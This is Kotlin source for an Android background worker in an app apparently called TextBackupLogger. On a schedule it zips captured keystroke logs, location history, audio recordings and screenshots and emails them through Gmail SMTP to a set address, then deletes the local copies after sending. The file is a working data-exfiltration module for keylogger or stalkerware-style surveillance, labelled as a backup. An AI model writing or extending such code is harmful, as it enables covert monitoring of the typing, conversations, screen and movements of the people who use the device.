package com.elsayad.textlogger

import android.content.Context
import android.os.Build
import androidx.work.CoroutineWorker
import androidx.work.WorkerParameters
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.withContext
import java.io.BufferedOutputStream
import java.io.File
import java.io.FileOutputStream
import java.text.SimpleDateFormat
import java.util.Date
import java.util.Locale
import java.util.Properties
import java.util.zip.ZipEntry
import java.util.zip.ZipOutputStream
import javax.activation.CommandMap
import javax.activation.DataHandler
import javax.activation.FileDataSource
import javax.activation.MailcapCommandMap
import javax.mail.AuthenticationFailedException
import javax.mail.Authenticator
import javax.mail.Message
import javax.mail.PasswordAuthentication
import javax.mail.Session
import javax.mail.Transport
import javax.mail.internet.InternetAddress
import javax.mail.internet.MimeBodyPart
import javax.mail.internet.MimeMessage
import javax.mail.internet.MimeMultipart

class EmailWorker(
    appContext: Context,
    workerParams: WorkerParameters
) : CoroutineWorker(appContext, workerParams) {

    override suspend fun doWork(): Result = withContext(Dispatchers.IO) {
        val prefs = PrefsManager(applicationContext)
        val email = prefs.email.trim()
        val appPassword = prefs.appPassword.replace(" ", "").trim()
        val isTest = inputData.getBoolean("IS_TEST", false)

        if (email.isBlank() || appPassword.isBlank()) {
            prefs.lastSendStatus = "Failed: Please enter your email and App Password first"
            return@withContext Result.failure()
        }

        // Capture a fresh location snapshot if permission is granted before reading logs
        if (prefs.liveLocationEnabled) {
            LocationTracker.captureLastKnownLocation(applicationContext)?.let { loc ->
                LocationTracker.recordLocation(applicationContext, loc)
            }
        }

        // Read a snapshot of the log without clearing it before confirming delivery
        val snapshotBytes = PrefsManager.readLogsSnapshot(applicationContext)
        val logsContent = snapshotBytes.toString(Charsets.UTF_8)
        val hasRealLogs = logsContent.isNotBlank()

        val locationSnapshotBytes = PrefsManager.readLocationSnapshot(applicationContext)
        val locationContent = locationSnapshotBytes.toString(Charsets.UTF_8)
        val hasLocationLogs = locationContent.isNotBlank()

        val audioFiles = PrefsManager.listCompletedAudioFiles(applicationContext)
        val hasAudioFiles = audioFiles.isNotEmpty()

        val screenFiles = PrefsManager.listCompletedScreenCaptures(applicationContext)
        val hasScreenFiles = screenFiles.isNotEmpty()

        if (!hasRealLogs && !hasLocationLogs && !hasAudioFiles && !hasScreenFiles && !isTest) {
            val now = SimpleDateFormat("yyyy-MM-dd HH:mm", Locale.US).format(Date())
            val minutes = prefs.intervalMinutes
            val unit = if (minutes == 1L) "minute" else "minutes"
            prefs.lastSendStatus = "Skipped ($now): No new logs, location, audio, or screenshots in the last $minutes $unit"
            return@withContext Result.success()
        }

        val finalContentBytes = when {
            hasRealLogs -> snapshotBytes
            hasLocationLogs || hasAudioFiles || hasScreenFiles -> null
            else -> "Test message from TextBackupLogger on ${Build.MODEL}\n".toByteArray(Charsets.UTF_8)
        }

        val finalLocationBytes = if (hasLocationLogs) locationSnapshotBytes else null
        val latestLocationText = prefs.lastLocationSummary

        try {
            sendBatchedEmails(
                email = email,
                appPassword = appPassword,
                contentBytes = finalContentBytes,
                hasRealLogs = hasRealLogs,
                snapshotBytes = snapshotBytes,
                locationBytes = finalLocationBytes,
                hasLocationLogs = hasLocationLogs,
                locationSnapshotBytes = locationSnapshotBytes,
                latestLocationText = latestLocationText,
                audioFiles = audioFiles,
                screenFiles = screenFiles
            )
            val now = SimpleDateFormat("yyyy-MM-dd HH:mm:ss", Locale.US).format(Date())
            prefs.lastSendStatus = "Sent successfully at: $now"
            Result.success()
        } catch (e: Exception) {
            e.printStackTrace()
            // Logs, location, audio, and screenshots remain safely stored if connection or sending fails
            val now = SimpleDateFormat("yyyy-MM-dd HH:mm", Locale.US).format(Date())
            prefs.lastSendStatus = "Send failed ($now): ${e.localizedMessage ?: "Connection error"}"
            if (isTest) Result.failure() else Result.retry()
        }
    }

    private fun sendBatchedEmails(
        email: String,
        appPassword: String,
        contentBytes: ByteArray?,
        hasRealLogs: Boolean,
        snapshotBytes: ByteArray,
        locationBytes: ByteArray?,
        hasLocationLogs: Boolean,
        locationSnapshotBytes: ByteArray,
        latestLocationText: String,
        audioFiles: List<File>,
        screenFiles: List<File>
    ) {
        val maxBatchBytes = 15L * 1024L * 1024L
        val maxSingleFileBytes = 18L * 1024L * 1024L

        val validAudio = audioFiles.filter { it.exists() && it.length() in 1L..maxSingleFileBytes }
        val validScreens = screenFiles.filter { it.exists() && it.length() in 1L..maxSingleFileBytes }

        // Build batches of media files so each email stays safely under Gmail's 25 MB limit
        val mediaBatches = mutableListOf<Pair<List<File>, List<File>>>()
        var currentAudio = mutableListOf<File>()
        var currentScreens = mutableListOf<File>()
        var currentBytes = (contentBytes?.size ?: 0).toLong() + (locationBytes?.size ?: 0).toLong()

        for (file in validAudio) {
            val size = file.length()
            if (currentBytes + size > maxBatchBytes && (currentAudio.isNotEmpty() || currentScreens.isNotEmpty())) {
                mediaBatches.add(currentAudio to currentScreens)
                currentAudio = mutableListOf()
                currentScreens = mutableListOf()
                currentBytes = 0L
            }
            currentAudio.add(file)
            currentBytes += size
        }

        for (file in validScreens) {
            val size = file.length()
            if (currentBytes + size > maxBatchBytes && (currentAudio.isNotEmpty() || currentScreens.isNotEmpty())) {
                mediaBatches.add(currentAudio to currentScreens)
                currentAudio = mutableListOf()
                currentScreens = mutableListOf()
                currentBytes = 0L
            }
            currentScreens.add(file)
            currentBytes += size
        }

        if (currentAudio.isNotEmpty() || currentScreens.isNotEmpty() || mediaBatches.isEmpty()) {
            mediaBatches.add(currentAudio to currentScreens)
        }

        mediaBatches.forEachIndexed { index, (batchAudio, batchScreens) ->
            val includeLogs = (index == 0)
            sendZippedEmail(
                email = email,
                appPassword = appPassword,
                contentBytes = if (includeLogs) contentBytes else null,
                locationBytes = if (includeLogs) locationBytes else null,
                latestLocationText = if (includeLogs) latestLocationText else "",
                audioFiles = batchAudio,
                screenFiles = batchScreens,
                batchIndex = index + 1,
                totalBatches = mediaBatches.size
            )

            // Clear only the confirmed sent items for this batch
            if (includeLogs) {
                if (hasRealLogs) {
                    PrefsManager.clearSentLogs(applicationContext, snapshotBytes)
                }
                if (hasLocationLogs) {
                    PrefsManager.clearSentLocation(applicationContext, locationSnapshotBytes)
                }
            }
            if (batchAudio.isNotEmpty()) {
                PrefsManager.deleteSentAudioFiles(batchAudio)
            }
            if (batchScreens.isNotEmpty()) {
                PrefsManager.deleteSentScreenCaptures(batchScreens)
            }
        }
    }

    private fun registerMailcapHandlers() {
        val mc = CommandMap.getDefaultCommandMap() as? MailcapCommandMap ?: MailcapCommandMap()
        mc.addMailcap("text/html;; x-java-content-handler=com.sun.mail.handlers.text_html")
        mc.addMailcap("text/xml;; x-java-content-handler=com.sun.mail.handlers.text_xml")
        mc.addMailcap("text/plain;; x-java-content-handler=com.sun.mail.handlers.text_plain")
        mc.addMailcap("multipart/*;; x-java-content-handler=com.sun.mail.handlers.multipart_mixed")
        mc.addMailcap("message/rfc822;; x-java-content-handler=com.sun.mail.handlers.message_rfc822")
        CommandMap.setDefaultCommandMap(mc)
    }

    private fun sendZippedEmail(
        email: String,
        appPassword: String,
        contentBytes: ByteArray?,
        locationBytes: ByteArray?,
        latestLocationText: String,
        audioFiles: List<File>,
        screenFiles: List<File>,
        batchIndex: Int,
        totalBatches: Int
    ) {
        val deviceName = "${Build.MANUFACTURER}_${Build.MODEL}".replace(" ", "_")
        val fileTimestamp = SimpleDateFormat("yyyy-MM-dd_HH-mm-ss", Locale.US).format(Date())
        val partSuffix = if (totalBatches > 1) "_part${batchIndex}of${totalBatches}" else ""
        val zipFileName = "Log_${deviceName}_${fileTimestamp}${partSuffix}.zip"
        val txtFileName = "Keyboard_Log_${fileTimestamp}.txt"
        val locationFileName = "Location_Log_${fileTimestamp}.txt"

        val tempZipFile = File(applicationContext.cacheDir, zipFileName)
        try {
            ZipOutputStream(BufferedOutputStream(FileOutputStream(tempZipFile))).use { zos ->
                if (contentBytes != null) {
                    zos.putNextEntry(ZipEntry(txtFileName))
                    zos.write(contentBytes)
                    zos.closeEntry()
                }

                if (locationBytes != null) {
                    zos.putNextEntry(ZipEntry(locationFileName))
                    zos.write(locationBytes)
                    zos.closeEntry()
                }

                for (audioFile in audioFiles) {
                    if (audioFile.exists() && audioFile.length() > 0L) {
                        zos.putNextEntry(ZipEntry(audioFile.name))
                        audioFile.inputStream().use { input ->
                            input.copyTo(zos)
                        }
                        zos.closeEntry()
                    }
                }

                for (screenFile in screenFiles) {
                    if (screenFile.exists() && screenFile.length() > 0L) {
                        zos.putNextEntry(ZipEntry(screenFile.name))
                        screenFile.inputStream().use { input ->
                            input.copyTo(zos)
                        }
                        zos.closeEntry()
                    }
                }
            }

            val bodyText = buildString {
                append("Attached is the compressed backup from $deviceName ($fileTimestamp).")
                if (totalBatches > 1) {
                    append(" (Part $batchIndex of $totalBatches)")
                }
                append("\n\nIncluded in this email:")
                append("\n- Keyboard_Log: ").append(if (contentBytes != null) "${contentBytes.size} bytes" else "0 bytes (empty)")
                append("\n- Location_Log: ").append(if (locationBytes != null) "${locationBytes.size} bytes" else "0 bytes (empty)")
                append("\n- Audio files: ").append(audioFiles.size)
                append("\n- Screenshots: ").append(screenFiles.size)
                if (latestLocationText.isNotBlank()) {
                    append("\n\nLatest Live Location:\n")
                    append(latestLocationText)
                }
            }

            val subjectText = if (totalBatches > 1) {
                "Android Keyboard Log - $deviceName ($fileTimestamp) [$batchIndex/$totalBatches]"
            } else {
                "Android Keyboard Log - $deviceName ($fileTimestamp)"
            }

            val prevClassLoader = Thread.currentThread().contextClassLoader
            try {
                Thread.currentThread().contextClassLoader = EmailWorker::class.java.classLoader
                registerMailcapHandlers()

                try {
                    sendViaSmtp(
                        props = buildSsl465Props(),
                        email = email,
                        appPassword = appPassword,
                        subjectText = subjectText,
                        bodyText = bodyText,
                        zipFile = tempZipFile,
                        zipFileName = zipFileName
                    )
                } catch (e: AuthenticationFailedException) {
                    throw e
                } catch (primaryError: Exception) {
                    // Fallback to port 587 STARTTLS if port 465 SSL fails on this network
                    sendViaSmtp(
                        props = buildStartTls587Props(),
                        email = email,
                        appPassword = appPassword,
                        subjectText = subjectText,
                        bodyText = bodyText,
                        zipFile = tempZipFile,
                        zipFileName = zipFileName
                    )
                }
            } finally {
                Thread.currentThread().contextClassLoader = prevClassLoader
            }
        } finally {
            if (tempZipFile.exists()) {
                tempZipFile.delete()
            }
        }
    }

    private fun buildSsl465Props(): Properties = Properties().apply {
        put("mail.smtp.host", "smtp.gmail.com")
        put("mail.smtp.port", "465")
        put("mail.smtp.auth", "true")
        put("mail.smtp.ssl.enable", "true")
        put("mail.smtp.ssl.trust", "smtp.gmail.com")
        put("mail.smtp.connectiontimeout", "15000")
        put("mail.smtp.timeout", "60000")
        put("mail.smtp.writetimeout", "60000")
    }

    private fun buildStartTls587Props(): Properties = Properties().apply {
        put("mail.smtp.host", "smtp.gmail.com")
        put("mail.smtp.port", "587")
        put("mail.smtp.auth", "true")
        put("mail.smtp.starttls.enable", "true")
        put("mail.smtp.starttls.required", "true")
        put("mail.smtp.ssl.trust", "smtp.gmail.com")
        put("mail.smtp.connectiontimeout", "15000")
        put("mail.smtp.timeout", "60000")
        put("mail.smtp.writetimeout", "60000")
    }

    private fun sendViaSmtp(
        props: Properties,
        email: String,
        appPassword: String,
        subjectText: String,
        bodyText: String,
        zipFile: File,
        zipFileName: String
    ) {
        val session = Session.getInstance(props, object : Authenticator() {
            override fun getPasswordAuthentication(): PasswordAuthentication {
                return PasswordAuthentication(email, appPassword)
            }
        })

        val message = MimeMessage(session).apply {
            setFrom(InternetAddress(email))
            setRecipients(Message.RecipientType.TO, InternetAddress.parse(email))
            subject = subjectText

            val textPart = MimeBodyPart().apply {
                setText(bodyText, "UTF-8")
            }

            val attachmentPart = MimeBodyPart().apply {
                dataHandler = DataHandler(FileDataSource(zipFile))
                fileName = zipFileName
            }

            val multipart = MimeMultipart().apply {
                addBodyPart(textPart)
                addBodyPart(attachmentPart)
            }

            setContent(multipart)
        }

        Transport.send(message)
    }
}
